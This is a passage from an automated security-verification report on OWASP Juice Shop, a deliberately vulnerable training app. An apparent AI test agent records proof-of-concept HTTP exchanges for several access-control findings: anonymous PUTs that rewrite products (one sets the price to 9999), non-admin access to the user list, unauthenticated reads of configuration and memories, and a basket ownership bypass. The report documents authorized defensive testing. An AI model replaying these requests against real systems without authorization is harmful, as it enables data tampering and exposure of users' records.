- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `POST /api/Products` | account-2 | 201, 262 bytes |
| **3** | `GET /api/Products/64` | account-2 | 200, 262 bytes |
| **4** | `PUT /api/Products/64` | anonymous | 200, 262 bytes |
| **5** | `GET /api/Products/64` | account-2 | 200, 262 bytes |

##### Evidence images

![Evidence image evidence/T-065-315033e8537aedef-product-update-endpoint-lacks-authorization-http-1.png](evidence/T-065-315033e8537aedef-product-update-endpoint-lacks-authorization-http-1.png)

![Evidence image evidence/T-065-315033e8537aedef-product-update-endpoint-lacks-authorization-http-2.png](evidence/T-065-315033e8537aedef-product-update-endpoint-lacks-authorization-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-065-315033e8537aedef-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An anonymous request (no role/credentials) sent PUT /api/Products/64 with body {"description":"vrf4bc6cf631522903b"} and received HTTP 200 with the updated description, then account-2's own GET of the same product confirmed the change persisted, showing any unauthenticated client can rewrite product data.
```

**Normal request · step 2** · `POST /api/Products` as account-2 → 201, 262 bytes

```text
Test agent: Owner (account-2) creates a test product with a marker
```

```http
POST /api/Products HTTP/1.1

{"name":"vrf4bc6cf6360d3a555","description":"vrf4bc6cf6360d3a555","price":5}

HTTP/1.1 201 Created
location: /api/Products/64
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":64,"name":"vrf4bc6cf6360d3a555","description":"vrf4bc6cf6360d3a555","price":5,"updatedAt":"2027-01-01T21:54:58.671Z","createdAt":"2027-01-01T21:54:58.671Z","deluxePrice":null,"image":null,"alternateImages":null,"deletedAt":null}}
```

**Normal request · step 3** · `GET /api/Products/64` as account-2 → 200, 262 bytes

```text
Test agent: Owner reads back the product, confirming the marker is stored
```

```http
GET /api/Products/64 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":64,"name":"vrf4bc6cf6360d3a555","description":"vrf4bc6cf6360d3a555","price":5,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2027-01-01T21:54:58.671Z","updatedAt":"2027-01-01T21:54:58.671Z","deletedAt":null}}
```

**Attack · step 4** · `PUT /api/Products/64` as anonymous → 200, 262 bytes

```text
Test agent: Unauthenticated PUT changes the product's description to second_marker
⟦vrf4bc6cf631522903b⟧: marker sent by anonymous request with no auth
```

```http
PUT /api/Products/64 HTTP/1.1

{"description":"⟦vrf4bc6cf631522903b⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":64,"name":"vrf4bc6cf6360d3a555","description":"vrf4bc6cf631522903b","price":5,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2027-01-01T21:54:58.671Z","updatedAt":"2027-01-01T21:55:08.521Z","deletedAt":null}}
```

**Outcome · step 5** · `GET /api/Products/64` as account-2 → 200, 262 bytes

```text
Test agent: Owner's re-read shows the attacker's change persisted
⟦vrf4bc6cf631522903b⟧: marker persisted and visible to owner
```

```http
GET /api/Products/64 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":64,"name":"vrf4bc6cf6360d3a555","description":"⟦vrf4bc6cf631522903b⟧","price":5,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2027-01-01T21:54:58.671Z","updatedAt":"2027-01-01T21:55:08.521Z","deletedAt":null}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Products/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses.
- **Result** — A request without a login changed a record that account-2 created; account-2's next read showed its marker.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Products/:id

the agent said: "Anonymous PUT /api/Products/:id can modify a product owned by account-2 because the authorization check is commented out at server.ts:400."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-065-315033e8537aedef-exchanges.json`, `evidence/T-065-315033e8537aedef-poc.har`, `evidence/T-065-315033e8537aedef-product-update-endpoint-lacks-authorization-http-1.png`, `evidence/T-065-315033e8537aedef-product-update-endpoint-lacks-authorization-http-2.png`

<a id="t-066"></a>
#### 🟥 T-066 · Product update route lacks authorization and field allow-list — server.ts:538

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-862 · access control | clear | 2027-01-01 22:02 CET | [F-066](../assessment/appsec-assessment-juice-shop-standard.html#t-066) |

**What the test showed:** Missing authorization, because a request without login changed the record that account-1 created.

- ✓ **Access shown:** without login got the answer (step 4).
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-066; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** Tested on a resource account-1 created and a request without a login wrote to; the record with the markers stays on the target.
- **Deviation:** the owner created its own test resource with POST /api/Products, a route the assessment names for this resource outside this finding (VER-043).
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `POST /api/Products` | account-1 | 201, 263 bytes |
| **3** | `GET /api/Products/58` | account-1 | 200, 263 bytes |
| **4** | `PUT /api/Products/58` | anonymous | 200, 265 bytes |
| **5** | `GET /api/Products/58` | account-1 | 200, 265 bytes |

##### Evidence images

![Evidence image evidence/T-066-product-update-route-lacks-authorization-and-field-allow-http-1.png](evidence/T-066-product-update-route-lacks-authorization-and-field-allow-http-1.png)

![Evidence image evidence/T-066-product-update-route-lacks-authorization-and-field-allow-http-3.png](evidence/T-066-product-update-route-lacks-authorization-and-field-allow-http-3.png)

![Evidence image evidence/T-066-product-update-route-lacks-authorization-and-field-allow-explanation-1.png](evidence/T-066-product-update-route-lacks-authorization-and-field-allow-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-066-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An unauthenticated PUT to /api/Products/58 changed name, description, and price of account-1's product; the owner's later read confirms it persisted. This shows missing authorization only — not an unrestricted field allow-list.
```

**Normal request · step 2** · `POST /api/Products` as account-1 → 201, 263 bytes

```text
Test agent: account-1 creates a product
```

```http
POST /api/Products HTTP/1.1

{"name":"vrfff58fa7efbe3122b","description":"vrfff58fa7efbe3122b","price":10}

HTTP/1.1 201 Created
location: /api/Products/58
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":58,"name":"vrfff58fa7efbe3122b","description":"vrfff58fa7efbe3122b","price":10,"updatedAt":"2027-01-01T21:02:10.090Z","createdAt":"2027-01-01T21:02:10.090Z","deluxePrice":null,"image":null,"alternateImages":null,"deletedAt":null}}
```

**Normal request · step 3** · `GET /api/Products/58` as account-1 → 200, 263 bytes

```text
Test agent: account-1 reads back its product
```

```http
GET /api/Products/58 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":58,"name":"vrfff58fa7efbe3122b","description":"vrfff58fa7efbe3122b","price":10,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2027-01-01T21:02:10.090Z","updatedAt":"2027-01-01T21:02:10.090Z","deletedAt":null}}
```

**Attack · step 4** · `PUT /api/Products/58` as anonymous → 200, 265 bytes

```text
Test agent: unauthenticated PUT changes the product's name, description, and price
⟦PUT /api/Products/58 HTTP/1.1⟧: sent without any authorization/cookie header
⟦"price":9999⟧: unauthenticated request overwrote account-1's product price
```

```http
⟦PUT /api/Products/58 HTTP/1.1⟧

{"name":"vrfff58fa7e53a0d7a9","description":"vrfff58fa7e53a0d7a9","price":9999}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":58,"name":"vrfff58fa7e53a0d7a9","description":"vrfff58fa7e53a0d7a9",⟦"price":9999⟧,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2027-01-01T21:02:10.090Z","updatedAt":"2027-01-01T21:02:18.326Z","deletedAt":null}}
```

**Outcome · step 5** · `GET /api/Products/58` as account-1 → 200, 265 bytes

```text
Test agent: account-1 reads the product again and sees the attacker's change persisted
⟦"updatedAt":"2027-01-01T21:02:18.326Z"⟧: owner's own read shows the unauthenticated change persisted
```

```http
GET /api/Products/58 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":58,"name":"vrfff58fa7e53a0d7a9","description":"vrfff58fa7e53a0d7a9","price":9999,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2027-01-01T21:02:10.090Z",⟦"updatedAt":"2027-01-01T21:02:18.326Z"⟧,"deletedAt":null}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Products/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses.
- **Result** — A request without a login changed a record that account-1 created; account-1's next read showed its marker.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Products/:id

the agent said: "PUT /api/Products/:id lacks authorization, so another identity (or unauthenticated) can change a product owned/created by account-1, including price, without credentials."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-066-exchanges.json`, `evidence/T-066-poc.har`, `evidence/T-066-product-update-route-lacks-authorization-and-field-allow-http-1.png`, `evidence/T-066-product-update-route-lacks-authorization-and-field-allow-http-3.png`, `evidence/T-066-product-update-route-lacks-authorization-and-field-allow-explanation-1.png` · [test details](#details-t-066)

<a id="t-116"></a>
#### 🟥 T-116 · User list exposed to any authenticated caller — server.ts:638

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟡 Medium, unchanged | CWE-862 · access control | clear | 2027-01-01 21:45 CET | [F-116](../assessment/appsec-assessment-juice-shop-standard.html#t-116) |

**What the test showed:** Missing authorization, because account-1 gets the same answer from GET /rest/user/authentication-details as the privileged account admin-1.

- ✓ **Access shown:** account-1 got the answer of step 2, identical as compared in code (step 3).
- ✓ **Control:** without login: 401 (step 5), so the resource is not open to everyone.
- ✓ **Rule:** Only a privileged account may use the function. Source: assumed by the Verifier for finding T-116; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** The access comparison and its expected restriction are recorded separately.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/user/authentication-details` | admin-1 | 200, 8976 bytes |
| **3** | `GET /rest/user/authentication-details` | account-1 | 200, 8976 bytes |
| **4** | `GET /rest/user/authentication-details` | account-2 | 200, 8976 bytes |
| **5** | `GET /rest/user/authentication-details` | anonymous | 401, 972 bytes |
| **6** | `GET /rest/user/vrfc819f17d7482f5e8` | anonymous | 500, 2460 bytes |

##### Evidence images

![Evidence image evidence/T-116-e2c52e47bd56444d-user-list-exposed-to-any-authenticated-caller-http-1.png](evidence/T-116-e2c52e47bd56444d-user-list-exposed-to-any-authenticated-caller-http-1.png)

![Evidence image evidence/T-116-e2c52e47bd56444d-user-list-exposed-to-any-authenticated-caller-http-4.png](evidence/T-116-e2c52e47bd56444d-user-list-exposed-to-any-authenticated-caller-http-4.png)

![Evidence image evidence/T-116-e2c52e47bd56444d-user-list-exposed-to-any-authenticated-caller-explanation-2.png](evidence/T-116-e2c52e47bd56444d-user-list-exposed-to-any-authenticated-caller-explanation-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-116-e2c52e47bd56444d-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, whose answer is withheld or not kept; the excerpt of step 3, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 6, whose answer is withheld or not kept.

```text
Test agent's account: Any authenticated user, not just admins, can call GET /rest/user/authentication-details and get the identical admin response (8976 bytes). Without credentials the route is refused with 401, and an unrelated path 500s, showing the exposure applies broadly to authenticated users, not just to one account or to everyone.
```

**Normal request · step 2** · `GET /rest/user/authentication-details` as admin-1 → 200, 8976 bytes

```text
Test agent: Admin account requests the authentication-details endpoint
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 3** · `GET /rest/user/authentication-details` as account-1 → 200, 8976 bytes

```text
Test agent: Non-admin account-1 requests the same endpoint, gets identical response
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Control · step 4** · `GET /rest/user/authentication-details` as account-2 → 200, 8976 bytes

```text
Test agent: Second non-admin account-2 also gets the identical response
⟦HTTP/1.1 200 OK⟧: Same as steps 2-3: second non-admin account also reaches privileged data
```

```http
GET /rest/user/authentication-details HTTP/1.1

⟦HTTP/1.1 200 OK⟧

[body not kept: compared in code only (VER-057)]
```

**Control · step 5** · `GET /rest/user/authentication-details` as anonymous → 401, 972 bytes

```text
Test agent: Request without any credentials is rejected
⟦HTTP/1.1 401 Unauthorized⟧: Shows the endpoint is not open to everyone without login
```

```http
GET /rest/user/authentication-details HTTP/1.1

⟦HTTP/1.1 401 Unauthorized⟧
content-type: text/html; charset=utf-8

⟦HTTP/1.1 401 Unauthorized⟧
```

**Control · step 6** · `GET /rest/user/vrfc819f17d7482f5e8` as anonymous → 500, 2460 bytes

```text
Test agent: Unrelated random path returns a server error, not the same data
⟦HTTP/1.1 500 Internal Server Error⟧: Control path rules out a coincidental identical response
```

```http
GET /rest/user/vrfc819f17d7482f5e8 HTTP/1.1

⟦HTTP/1.1 500 Internal Server Error⟧

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/user/authentication-details` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses.
- **Result** — A normal account got the same answer as the privileged account.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/user/authentication-details
Responses  crafted 200, 8976 B · 401, 972 B · 500, 2460 B

the agent said: "A non-admin authenticated account can call GET /rest/user/authentication-details and receive all user records, a function meant only for admins."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-116-e2c52e47bd56444d-exchanges.json`, `evidence/T-116-e2c52e47bd56444d-poc.har`, `evidence/T-116-e2c52e47bd56444d-user-list-exposed-to-any-authenticated-caller-http-1.png`, `evidence/T-116-e2c52e47bd56444d-user-list-exposed-to-any-authenticated-caller-http-4.png`, `evidence/T-116-e2c52e47bd56444d-user-list-exposed-to-any-authenticated-caller-explanation…` · [test details](#details-t-116)

<a id="t-100"></a>
#### 🟥 T-100 · Unauthenticated application configuration — routes/appConfiguration.ts:15

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟡 Medium → 🟠 High** | CWE-200 · access control | clear | 2027-01-01 21:57 CET | [F-100](../assessment/appsec-assessment-juice-shop-standard.html#t-100) |

**What the test showed:** Exposure of sensitive information, because without a login, GET /rest/admin/application-configuration returns the same answer as for admin-1.

- ✓ **Access shown:** without login got the answer of step 2, identical as compared in code (step 3).
- ✓ **Control:** random path next to it, without login: 500 (step 4), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-100; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** The access comparison and its expected restriction are recorded separately.
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity Medium → High.
- **Application screenshot:** none, The browser read neither the cited resource nor another response with a selected value that carries the finding's marker, or the page did not show it.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/admin/application-configuration` | admin-1 | 200, 36158 bytes |
| **3** | `GET /rest/admin/application-configuration` | anonymous | 200, 36158 bytes |
| **4** | `GET /rest/admin/vrf70bf7cb9f8fca61d` | anonymous | 500, 2462 bytes |
| 8 | `GET /rest/admin/application-configuration` | admin-1 | 200, 36158 bytes |

##### Evidence images

![Evidence image evidence/T-100-unauthenticated-application-configuration-http-1.png](evidence/T-100-unauthenticated-application-configuration-http-1.png)

![Evidence image evidence/T-100-unauthenticated-application-configuration-http-2.png](evidence/T-100-unauthenticated-application-configuration-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-100-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An unauthenticated request to /rest/admin/application-configuration returned the exact same 200 OK response (identical length, same config JSON) as the request made with admin-1 credentials, while an unrelated admin path returned a 500 error. This shows the internal application configuration (server settings, application metadata, chatbot model details, etc.) is exposed to anyone without logging …
```

**Normal request · step 2** · `GET /rest/admin/application-configuration` as admin-1 → 200, 36158 bytes

```text
Test agent: Admin-authenticated request to the configuration endpoint returns 200 with the full config (response withheld in this r…
```

```http
GET /rest/admin/application-configuration HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 3** · `GET /rest/admin/application-configuration` as anonymous → 200, 36158 bytes

```text
Test agent: Same endpoint requested with no credentials at all returns 200 OK with the identical configuration data.
⟦"server":{"port":3000,"basePath":"","baseUrl":"http://localhost:3000"}⟧: internal server configuration exposed without authentication
⟦"chatBot":{"name":"Juicy the Smart Assistant","avatar":"JuicyChatBot.png","model":"gemma4:e4b"⟧: internal chatbot/model configuration exposed without authentication
```

```http
GET /rest/admin/application-configuration HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"config":{⟦"server":{"port":3000,"basePath":"","baseUrl":"http://localhost:3000"}⟧,"application":{"domain":"juice-sh.op","name":"OWASP Juice Shop","logo":"JuiceShop_Logo.png","favicon":"favicon_js.ico","theme":"bluegrey-lightgreen","showVersionNumber":true,"showGitHubLinks":true,"localBackupEnabled":true,"numberOfRandomFakeUsers":0,"altcoinName":"Juicycoin","privacyContactEmail":"donotreply@owasp-juice.shop","customMetricsPrefix":"juiceshop",⟦"chatBot":{"name":"Juicy the Smart Assistant","avatar":"JuicyChatBot.png","model":"gemma4:e4b"⟧,"llmMaxRetries":2,"sampleQuestions":["CHATBOT_PROMPT_RECOMME
```

**Control · step 4** · `GET /rest/admin/vrf70bf7cb9f8fca61d` as anonymous → 500, 2462 bytes

```text
Test agent: A random, non-existent sibling admin path returns a 500 error, confirming the identical 200 response in step 3 is not a…
```

```http
GET /rest/admin/vrf70bf7cb9f8fca61d HTTP/1.1

HTTP/1.1 500 Internal Server Error

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/admin/application-configuration` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses.
- **Result** — Without a login the same answer as admin-1, compared in code; a random path next to it: 500.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/admin/application-configuration
Responses  crafted 200, 36158 B · 500, 2462 B

the agent said: "The application-configuration route requires no authentication; an unauthenticated request should return the same config data as an authenticated admin request."
```

</details>

Cross-run key `routes/appconfiguration.ts|CWE-200` · files: `evidence/T-100-exchanges.json`, `evidence/T-100-poc.har`, `evidence/T-100-unauthenticated-application-configuration-http-1.png`, `evidence/T-100-unauthenticated-application-configuration-http-2.png` · [test details](#details-t-100)

<a id="t-101"></a>
#### 🟥 T-101 · Unauthenticated memories listing includes user records — routes/memory.ts:24

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report | Evidence review |
| --- | --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟡 Medium, unchanged | CWE-200 · access control | clear | 2027-01-01 21:58 CET | [F-101](../assessment/appsec-assessment-juice-shop-standard.html#t-101) | 1 open evidence issue |

**What the test showed:** Exposure of sensitive information, because without a login, GET /rest/memories returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 2, identical as compared in code (step 3).
- ✓ **Control:** random path next to it, without login: 500 (step 4), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-101; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** The access comparison and its expected restriction are recorded separately.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/memories` | account-1 | 200, 6183 bytes |
| **3** | `GET /rest/memories` | anonymous | 200, 6183 bytes |
| **4** | `GET /rest/vrf61aa47bbc0040ffa` | anonymous | 500, 2450 bytes |

##### Evidence images

![Evidence image evidence/T-101-unauthenticated-memories-listing-includes-user-records-http-1.png](evidence/T-101-unauthenticated-memories-listing-includes-user-records-http-1.png)

![Evidence image evidence/T-101-unauthenticated-memories-listing-includes-user-records-http-3.png](evidence/T-101-unauthenticated-memories-listing-includes-user-records-http-3.png)

![Evidence image evidence/T-101-unauthenticated-memories-listing-includes-user-records-explanation-1.png](evidence/T-101-unauthenticated-memories-listing-includes-user-records-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-101-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, whose answer is withheld or not kept; the excerpt of step 3, which is not an exact quote from its recorded answer; the excerpt of step 4, whose answer is withheld or not kept.

```text
Test agent's account: An unauthenticated GET to /rest/memories returns the same 200 OK, 6183-byte response as account-1's signed-in session, and the visible body includes joined User objects (email, role, etc.) with each memory — anyone without credentials can read other users' account data. A random unrelated path returns 500 for the same anonymous caller, ruling out a blanket no-auth server.
```

**Normal request · step 2** · `GET /rest/memories` as account-1 → 200, 6183 bytes

```text
Test agent: Signed-in account-1 requests the memories listing
```

```http
GET /rest/memories HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 3** · `GET /rest/memories` as anonymous → 200, 6183 bytes

```text
Test agent: Same request with no credentials returns an identical 200 response containing joined user records
```

```http
GET /rest/memories HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Control · step 4** · `GET /rest/vrf61aa47bbc0040ffa` as anonymous → 500, 2450 bytes

```text
Test agent: Unauthenticated request to an unrelated random path fails
```

```http
GET /rest/vrf61aa47bbc0040ffa HTTP/1.1

HTTP/1.1 500 Internal Server Error

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/memories` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses.
- **Result** — Without a login the same answer as account-1, compared in code; a random path next to it: 500.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/memories
Responses  crafted 200, 6183 B · 500, 2450 B

the agent said: "GET /rest/memories returns memory+user data to a signed-in account identically without credentials, proving missing auth middleware exposes user records."
```

</details>

Cross-run key `routes/memory.ts|CWE-200` · files: `evidence/T-101-exchanges.json`, `evidence/T-101-poc.har`, `evidence/T-101-unauthenticated-memories-listing-includes-user-records-http-1.png`, `evidence/T-101-unauthenticated-memories-listing-includes-user-records-http-3.png`, `evidence/T-101-unauthenticated-memories-listing-includes-user-records-explanation-1.png` · [test details](#details-t-101)

<a id="t-003"></a>
#### 🟦 T-003 · Missing basket ownership checks across basket routes

**Confirmed in code** (AppSec Analyzer, static analysis) · 🟠 High, unchanged

**Review** Technical QA needs attention

Runtime test: no result. No proof: only account-2 sent requests; the comparison with another account is missing.

**Limits:** 7 of 7 locations tested. Undecided at `routes/basket.ts:19`, `server.ts:640`, `routes/coupon.ts:18`, `routes/order.ts:35`, `server.ts:456`, `server.ts:641`, `server.ts:642`. The runtime test neither reproduced the weakness nor ruled it out.

[test details](#details-t-003)

##### 🟦 Location routes/basket.ts:19 · variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | needs-attention | 2027-01-01 21:29 CET | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. No proof: only account-2 sent requests; the comparison with another account is missing.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 6 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 1 HTTP response.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: only account-2 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id

the agent said: "Any authenticated user can read another user's basket by id via GET /rest/basket/:id, since ownership is not checked."
```

</details>

Cross-run key `routes/basket.ts|CWE-639` · files: `evidence/T-003-af04f0d134e4a3c2-poc.har`, `evidence/T-003-af04f0d134e4a3c2-missing-basket-ownership-checks-across-basket-routes-http…`

##### 🟦 Location server.ts:640

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | clear | 2027-01-01 22:34 CET | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `GET /rest/basket/1` | account-1 | 200, 1994 bytes |
| **4** | `GET /rest/basket/2` | account-2 | 200, 793 bytes |
| **5** | `GET /rest/basket/2` | account-1 | 200, 793 bytes |
| **6** | `GET /rest/basket/2` | anonymous | 401, 972 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-003-f1ff3d026318613f-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: The basket endpoint enforces login but not ownership. As account-1 we requested /rest/basket/2, a basket belonging to account-2 (UserId 2), and received the exact same basket contents account-2 itself sees. Without any credentials the same request is rejected, showing the only control in place is authentication, not ownership.
```

**Normal request · step 3** · `GET /rest/basket/1` as account-1 → 200, 1994 bytes

```text
Test agent: account-1 reads its own basket (id 1)
```

```http
GET /rest/basket/1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":1,"coupon":null,"UserId":1,"createdAt":"2027-01-01T19:09:20.932Z","updatedAt":"2027-01-01T19:09:20.932Z","Products":[{"id":1,"name":"Apple Juice (1000ml)"
```

**Normal request · step 4** · `GET /rest/basket/2` as account-2 → 200, 793 bytes

```text
Test agent: account-2 reads its own basket (id 2)
```

```http
GET /rest/basket/2 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":2,"coupon":null,"UserId":2,"createdAt":"2027-01-01T19:09:20.932Z","updatedAt":"2027-01-01T19:09:20.932Z","Products":[{"id":4,"name":"Raspberry Juice (1000ml)"
```

**Attack · step 5** · `GET /rest/basket/2` as account-1 → 200, 793 bytes

```text
Test agent: account-1 reads account-2's basket (id 2) without being its owner
⟦"UserId":2⟧: account-1 sees account-2's UserId on a basket it does not own
```

```http
GET /rest/basket/2 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":2,"coupon":null,⟦"UserId":2⟧,"createdAt":"2027-01-01T19:09:20.932Z","updatedAt":"2027-01-01T19:09:20.932Z","Products":[{"id":4,"name":"Raspberry Juice (1000ml)"
```

**Control · step 6** · `GET /rest/basket/2` as anonymous → 401, 972 bytes

```text
Test agent: same request without any credentials is rejected
⟦UnauthorizedError: No Authorization header was found⟧: only authentication, not ownership, is enforced
```

```http
GET /rest/basket/2 HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

<title>⟦UnauthorizedError: No Authorization header was found⟧</title>
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket list….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id

the agent said: "GET /rest/basket/:id lacks ownership check; account-1 can read account-2's basket and vice versa."
verdict not accepted: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both
